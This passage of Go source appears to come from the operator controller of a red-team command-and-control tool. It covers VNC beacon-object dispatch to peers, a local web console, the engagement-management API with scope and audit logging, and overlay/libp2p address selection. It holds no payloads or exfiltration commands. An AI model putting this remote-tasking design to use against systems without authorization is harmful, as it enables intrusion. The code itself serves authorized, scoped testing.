			return "", fmt.Errorf("not signed in or command rejected")
		}
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peerID, "vncbof (viewer)",
				fmt.Sprintf("os=%s arch=%s mode=%s host=%s port=%d", osName, arch, mode, host, port))
		}
		return cmdID, nil
	}
	// awaitFn lets the VNC session watch for the peer's async response to the
	// dispatched BOF (keyed by the command id vncDispatchFn returns) so a
	// loader-less peer's "not compiled" reply surfaces immediately instead of
	// the session stalling on the 60s dial-back timeout.
	vncAwaitFn := func(cmdID string, timeout time.Duration) (string, error) {
		return client.WaitAsync(cmdID, timeout)
	}
	mux.HandleFunc("/ws/vnc", vncview.Handler(vncDispatchFn, vncAwaitFn))

	// Start server in background
	go http.Serve(listener, mux)

	fmt.Printf("\n  %s📡 Graph Server%s\n", tui.Bold+tui.BrightWhite, tui.Reset)
	fmt.Printf("    %s│%s %sConsole%s   %s%s%s\n", tui.Gray, tui.Reset, tui.BrightCyan, tui.Reset, tui.Dim, url, tui.Reset)
	fmt.Printf("    %s│%s %sFiles%s     %s%s/files%s\n", tui.Gray, tui.Reset, tui.BrightCyan, tui.Reset, tui.Dim, url, tui.Reset)
	fmt.Printf("    %s│%s %sTopology%s  %s%s/topology%s\n", tui.Gray, tui.Reset, tui.BrightCyan, tui.Reset, tui.Dim, url, tui.Reset)
	fmt.Println()
	openBrowser(url)
}

func graphOff() {
	if graphServer == nil {
		fmt.Println(tui.Warn("Graph server not running"))
		return
	}
	graphServer.Close()
	graphServer = nil
	fmt.Println(tui.Info("Graph server stopped"))
}

func openBrowser(url string) {
	var cmd *exec.Cmd
	switch runtime.GOOS {
	case "darwin":
		cmd = exec.Command("open", url)
	case "windows":
		cmd = exec.Command("cmd", "/c", "start", url)
	default:
		cmd = exec.Command("xdg-open", url)
	}
	cmd.Start()
}

// registerEngagementHandlers wires the engagement management API
// (list/create/select/close/adopt) onto mux. Extracted from graphOn so the
// endpoints are testable via httptest without booting the whole graph server
// (which binds a port and opens a browser).
func registerEngagementHandlers(mux *http.ServeMux) {
	// Engagement management — list/create/select/close from the Settings modal.
	// Switching is LIVE (audit log, peer-notes, queue and BlueCheck re-point at the
	// selected engagement); all state persists on disk so a multi-week engagement
	// survives controller restarts. Loopback-only server; no secrets are accepted
	// here (scope is CIDRs/hosts only).
	mux.HandleFunc("/api/engagement", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		list, err := engagement.List()
		if err != nil {
			w.WriteHeader(http.StatusInternalServerError)
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		// Marshal a compact, secret-free view of each engagement.
		type engView struct {
			Name    string   `json:"name"`
			Status  string   `json:"status"`
			Created string   `json:"created"`
			Closed  string   `json:"closed,omitempty"`
			Scope   []string `json:"scope,omitempty"`
		}
		views := make([]engView, 0, len(list))
		for _, c := range list {
			views = append(views, engView{Name: c.Name, Status: string(c.Status), Created: c.Created, Closed: c.Closed, Scope: c.Scope})
		}
		resp := map[string]interface{}{
			"engagements": views,
			"active":      getActiveEngagement(),
		}
		// Fold in the daemon's engagement-sync view (the other operator's heads and
		// how they compare) so the UI can surface a peer's engagement that has no
		// local on-disk tree yet — and offer to adopt it. Best-effort: a daemon
		// without engsync wired just yields no "sync" key. The daemon's JSON is
		// passed through verbatim (json.RawMessage) — never re-shaped here.
		if client != nil {
			if raw, err := client.Send("eng-sync-status"); err == nil {
				sync := json.RawMessage(raw)
				if json.Valid(sync) {
					resp["sync"] = sync
				}
			}
		}
		json.NewEncoder(w).Encode(resp)
	})
	// POST {name} — adopt a peer operator's engagement head (inherit its owner to
	// reach the shared fixed state), materialise it on disk and switch to it. This
	// is the web-UI twin of the `eng-adopt` REPL command.
	mux.HandleFunc("/api/engagement/adopt", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		var body struct {
			Name string `json:"name"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		head, err := adoptEngagement(strings.TrimSpace(body.Name))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"ok":     true,
			"active": getActiveEngagement(),
			"owner":  head.OwnerKID,
		})
	})
	// POST {name, scope:[...]} — create a fresh engagement (does not switch to it).
	mux.HandleFunc("/api/engagement/new", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		var body struct {
			Name  string   `json:"name"`
			Scope []string `json:"scope"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		if _, err := engagement.New(strings.TrimSpace(body.Name), body.Scope); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{"ok": true, "name": strings.TrimSpace(body.Name)})
	})
	// POST {name} — switch the active engagement at runtime.
	mux.HandleFunc("/api/engagement/select", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		var body struct {
			Name string `json:"name"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		if err := switchEngagement(strings.TrimSpace(body.Name)); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{"ok": true, "active": getActiveEngagement()})
	})
	// POST {name, confirm:true} — close/archive an engagement. Refuses to close the
	// CURRENTLY-ACTIVE engagement (switch to another one first) so the live audit
	// log is never pulled out from under the running controller.
	mux.HandleFunc("/api/engagement/close", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		var body struct {
			Name    string `json:"name"`
			Confirm bool   `json:"confirm"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		name := strings.TrimSpace(body.Name)
		if !body.Confirm {
			json.NewEncoder(w).Encode(map[string]string{"error": "confirmation required"})
			return
		}
		if name != "" && name == getActiveEngagement() {
			json.NewEncoder(w).Encode(map[string]string{"error": "cannot close the active engagement — switch to another one first"})
			return
		}
		rep, err := engagement.Close(name)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"ok":       true,
			"name":     rep.Name,
			"archive":  rep.ArchivePath,
			"steps":    rep.Steps,
			"warnings": rep.Warnings,
		})
	})

	registerStoreHandlers(mux) // plan / clients / findings / report-findings API
}

// pickDialableAddr selects the first address from peerAddrs that the local node
// can dial, based on what transport form the local node itself uses.
//
// Classification: "TCP-form" addresses start with /ip4/, /ip6/, /dns4/, /dns6/,
// or /dns/ — the standard libp2p IP/DNS multiaddr components. Everything else is
// treated as overlay-form. The overlay protocol name is PSK-derived at runtime
// (see pkg/yggmesh.ProtocolName) and therefore cannot be matched by any fixed
// string literal. The negative rule "not a known TCP/DNS prefix" is the only
// correct approach. Do not replace it with a positive match against "ovl-" or
// any other literal — the name changes per deployment.
//
// Circuit relay addresses (form: <relay-addr>/p2p/<relay-id>/p2p-circuit) are
// handled correctly by the same rule because the relay leg's transport is always
// the leading component. A TCP-relay circuit starts with /ip4/ or /ip6/, so it
// is TCP-form; an overlay-relay circuit starts with the PSK-derived component,
// so it is overlay-form. The /p2p-circuit suffix does not affect classification.
//
// The local node's own addresses (from the "addrs" IPC command) determine which
// forms are available locally. An ovl+tcp bridge has both, so any peer address
// form is accepted.
//
// Contract: every non-empty address that satisfies the local form is a candidate.
// Empty strings in peerAddrs are skipped; they cannot be dialled and would
// reach client.Send("connect","") with no useful error.
//
// Returns ("", false) when nothing usable is found.
func pickDialableAddr(peerAddrs []string, localAddrs []string) (string, bool) {
	if len(peerAddrs) == 0 || len(localAddrs) == 0 {
		return "", false
	}

	var localHasTCP, localHasOvl bool
	for _, a := range localAddrs {
		if isTCPFormAddr(a) {
			localHasTCP = true
		} else {
			localHasOvl = true
		}
	}

	for _, a := range peerAddrs {
		if a == "" {
			continue // skip empty entries: cannot be dialled
		}
		if isTCPFormAddr(a) {
			if localHasTCP {
				return a, true
			}
		} else {
			if localHasOvl {
				return a, true
			}
		}
	}
	return "", false
}

// isTCPFormAddr reports whether addr is a TCP (or WebSocket/DNS) multiaddr, as
// opposed to an overlay-transport address. TCP-form addresses begin with one of
// the standard IP/DNS multiaddr components; overlay addresses begin with a
// PSK-derived protocol name that is never one of those.
func isTCPFormAddr(addr string) bool {
	return strings.HasPrefix(addr, "/ip4/") ||
		strings.HasPrefix(addr, "/ip6/") ||
		strings.HasPrefix(addr, "/dns4/") ||
		strings.HasPrefix(addr, "/dns6/") ||
		strings.HasPrefix(addr, "/dns/")
}

// auditWriteStatus reports a durable-log write failure, or nil when the log is
// healthy. It is nil rather than false so a client cannot mistake "no failure"
// for "no information".
func auditWriteStatus() map[string]any {
	if auditLog == nil {
		return nil
	}
	err, lost := auditLog.WriteFailure()
	if err == nil {
		return nil
	}
	return map[string]any{
		"error": err.Error(),
		"lost":  lost,
		"meaning": "the durable audit file has stopped accepting entries. The list " +
			"above comes from memory and will be gone when the controller exits. " +
			"Anything this console says is \"in the audit log\" from now on is not.",
	}
}
